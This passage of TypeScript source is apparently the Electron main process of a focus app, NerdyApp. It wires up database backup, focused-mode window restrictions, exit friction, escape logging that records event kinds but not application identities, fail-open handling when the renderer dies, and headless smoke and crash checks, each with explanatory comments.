           * false escape, in a log that is append-only and is the dataset
           * decision E1's `N` must be chosen from.
           */
          escaping.watcher?.expectOwnForegroundChange();
          void shell.openExternal('ms-settings:quiethours');
        },
      },
      backup:
        opened.backupTo === undefined
          ? null
          : async () => {
              const backupTo = opened.backupTo;
              if (backupTo === undefined) return null;
              const stamp = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);
              // Same reason as openDndSettings: a parentless native save dialog
              // takes the foreground for as long as it is open, and the app
               // opened it. That is not the user walking away.
              escaping.watcher?.expectOwnForegroundChange();
              const { canceled, filePath } = await dialog.showSaveDialog({
                title: 'Back up the NerdyApp database',
                defaultPath: `nerdyapp-backup-${stamp}.db`,
                filters: [{ name: 'SQLite database', extensions: ['db'] }],
              });
              if (canceled || filePath === undefined) return null;
              backupTo(filePath);
              return filePath;
            },
    });

    const win = createWindow(bindings);

    /*
     * The real FocusWindow. Every callback guards on isDestroyed(): dispose
     * runs at will-quit, when the window may already be gone, and releasing a
     * restriction must never be the thing that crashes the shutdown.
     *
     * The sleep-block id is bookkept here so unblockSleep is safe to call when
     * nothing was started — powerSaveBlocker.stop on a stale id is the crash
     * the double-release test in focused-mode.test.ts exists to prevent.
     */
    let sleepBlockId: number | null = null;
    focused.mode = new FocusedModeController({
      setFullScreen: (on) => {
        if (!win.isDestroyed()) win.setFullScreen(on);
      },
      setAlwaysOnTop: (on) => {
        if (!win.isDestroyed()) win.setAlwaysOnTop(on);
      },
      blockSleep: () => {
        if (sleepBlockId === null) sleepBlockId = powerSaveBlocker.start('prevent-display-sleep');
      },
      unblockSleep: () => {
        if (sleepBlockId !== null) {
          powerSaveBlocker.stop(sleepBlockId);
          sleepBlockId = null;
        }
      },
    });
    app.on('will-quit', () => {
      focused.mode?.dispose();
    });

    /*
     * Exit friction (P32A task 4). The gates live in the ExitController; this
     * is only the plumbing: the OS close event asks it, the doorbell rings the
     * renderer, and `closeWindow` uses destroy() rather than close() — close()
     * would re-enter this very handler, and although the controller would let
     * the second pass through, destroy() states the intent: the decision was
     * already made, there is nothing left to intercept.
     */
    exiting.ctrl = new ExitController({
      snapshot: () => controller.snapshot(),
      logExitAttempt: (a) =>
        opened.repositories.interruptions.logSessionEvent({
          sessionId: a.sessionId,
          kind: 'exit_attempt',
          occurredAt: a.occurredAt,
          blocked: a.blocked,
        }),
      push: () => pushSessionEvent(win.webContents, 'exit_attempt'),
      // A dead or hung renderer cannot answer a prompt, so a close must not be
      // blocked on one. `send` into a crashed webContents is a SILENT no-op —
      // the doorbell would ring into nothing and the window would never close.
      rendererAlive: () => !win.isDestroyed() && !win.webContents.isCrashed(),
      closeWindow: () => {
        if (!win.isDestroyed()) win.destroy();
      },
      now: () => new Date(),
    });
    win.on('close', (e) => {
      if (exiting.ctrl?.onCloseRequested() === true) e.preventDefault();
    });

    /*
     * THE ESCAPE LOG (P32B). The law lives in EscapeWatcher; this is only the
     * plumbing — which OS signals mean what, and how a completed absence
     * reaches the database and then the renderer.
     *
     * `blur`/`focus` are the window's own events (WM_ACTIVATE underneath) and
     * `powerMonitor` carries the lock pair. Neither tells this process WHICH
     * application took over, and nothing here asks: the log records the kind of
     * event and never the identity (data-model.md §3.6).
     *
     * `push` guards on isDestroyed, and that guard is load-bearing:
     * `webContents.send` on a destroyed window THROWS, and an absence can still
     * be in flight when completeExit destroys the window out from under it. The
     * rejection would land in a `focus` handler with nothing to catch it.
     */
    escaping.watcher = new EscapeWatcher({
      snapshot: () => controller.snapshot(),
      logEscape: (a) =>
        opened.repositories.interruptions.logSessionEvent({
          sessionId: a.sessionId,
          kind: a.kind,
          occurredAt: a.occurredAt,
          durationS: a.durationS,
          // Explicit rather than left to the column default: production code,
          // not the schema, decides this. focus-enforcement §7 records both
          // kinds as blocked = false — Tier 1 detects escapes, never blocks
          // them, and a `true` here would claim enforcement that does not exist.
          blocked: false,
        }),
      push: (kind) => {
        if (!win.isDestroyed()) pushSessionEvent(win.webContents, kind);
      },
      isWindowFocused: () => !win.isDestroyed() && win.isFocused(),
      now: () => new Date(),
    });
    win.on('blur', () => {
      escaping.watcher?.windowBlurred();
    });
    win.on('focus', () => {
      void escaping.watcher?.windowFocused().catch(escapeFailed('return'));
    });
    powerMonitor.on('lock-screen', () => {
      escaping.watcher?.screenLocked();
    });
    powerMonitor.on('unlock-screen', () => {
      void escaping.watcher?.screenUnlocked().catch(escapeFailed('unlock'));
    });

    /*
     * FAIL OPEN WHEN THE RENDERER DIES (focus-enforcement §2.3).
     *
     * Without this the window keeps whatever the session imposed — fullscreen,
     * always-on-top, display awake — around a blank page nobody can answer,
     * and the close handler keeps refusing. Releasing the restriction and the
     * pending prompt turns an unrecoverable trap into an ordinary broken
     * window the user can simply close.
     */
    const releaseForDeadRenderer = (why: string): void => {
      console.error(`[nerdyapp] releasing focus restrictions: ${why}`);
      exiting.ctrl?.releaseForDeadRenderer();
      focused.mode?.sync(null);
    };
    win.webContents.on('render-process-gone', (_e, details) => {
      releaseForDeadRenderer(`renderer gone (${details.reason})`);
    });
    win.on('unresponsive', () => {
      releaseForDeadRenderer('renderer unresponsive');
    });

    if (isSmoke) {
      // Surface everything that can silently swallow a renderer: a thrown
      // component, a failed preload, a CSP refusal. Without these the smoke
      // check reports "did not mount" and nothing about why.
      win.webContents.on('console-message', (e) => {
        console.log(`  [renderer:${e.level}] ${e.message} (${e.sourceId}:${String(e.lineNumber)})`);
      });
      win.webContents.on('preload-error', (_e, preloadPath, error) => {
        console.log(`  [preload-error] ${preloadPath}: ${error.message}`);
      });
      win.webContents.on('did-fail-load', (_e, code, desc, url) => {
        console.log(`  [did-fail-load] ${String(code)} ${desc} ${url}`);
      });
    }

    if (isSmoke) {
      // Headless verification that the renderer actually rendered. Reading the
      // DOM back is the only claim this can honestly make without a human at
      // the keyboard — it proves the window loaded and Vue mounted, and nothing
      // about how it looks. The visual check stays on Isaac's manual list.
      await new Promise<void>((resolve) => win.webContents.once('did-finish-load', () => { resolve(); }));

      if (isCrashArm) {
        // Deliberately does NOT exit: the parent kills this process, which is
        // the whole point. An orderly quit here would close the database and
        // write `ended_at`, leaving nothing for recovery to find.
        await runCrashArm(win);
        return;
      }
      if (isCrashVerify) {
        const recovered = await runCrashVerify(win);
        console.log(recovered ? '=== CRASH PASS ===' : '=== CRASH FAIL ===');
        app.exit(recovered ? 0 : 1);
        return;
      }

      const ok = await runSmokeFlow(win);
      /*
       * THE DUMP IS GUARDED, AND THE GUARD IS THE DIFFERENCE BETWEEN A FAILURE
       * AND A HANG.
       *
       * The flow's last step destroys the window on purpose (the leave path).
       * Reaching for `win.webContents` afterwards throws "Object has been
       * destroyed", and because this whole block sits inside a voided
       * `app.whenReady().then(...)`, that became an UNHANDLED REJECTION: the
       * verdict never printed, `app.exit` never ran, and the process sat there
       * until something killed it.
       *
       * So every failure occurring after the leave step reported as a timeout
       * rather than as a failure — a hang, which is the worst shape a check can
       * have because it looks like work. Found by probing the P32B debounce
       * red: the check failed correctly and the run then hung instead of saying
       * so. This is the same "never settles on a torn-down webContents" trap
       * `clickNoWait` documents, still live on the failure path.
       */
      if (!ok && !win.isDestroyed()) {
        const html = (await win.webContents
          .executeJavaScript('document.documentElement.outerHTML')
          .catch((error: unknown) => `<unavailable: ${String(error)}>`)) as string;
        console.log('=== OUTER HTML ===');
        console.log(html.slice(0, 2000));
      }
      console.log(ok ? '=== SMOKE PASS ===' : '=== SMOKE FAIL ===');
      app.exit(ok ? 0 : 1);
      return;
    }

    app.on('activate', () => {
      if (BrowserWindow.getAllWindows().length === 0) createWindow(bindings);
    });
  });

  app.on('window-all-closed', () => {
    /*
     * The smoke closes the window ON PURPOSE, as its last check — and it still
     * has a verdict to print and an exit code to choose. Quitting here took
     * the process down mid-flow, so the run ended 0 with neither the final
     * PASS line nor `=== SMOKE PASS ===` ever printed: a false green that
     * would have reported success however the leave path failed. The smoke
     * exits deliberately, via `app.exit`, or not at all.
     */
    if (isSmoke) return;
    if (process.platform !== 'darwin') app.quit();
  });
}
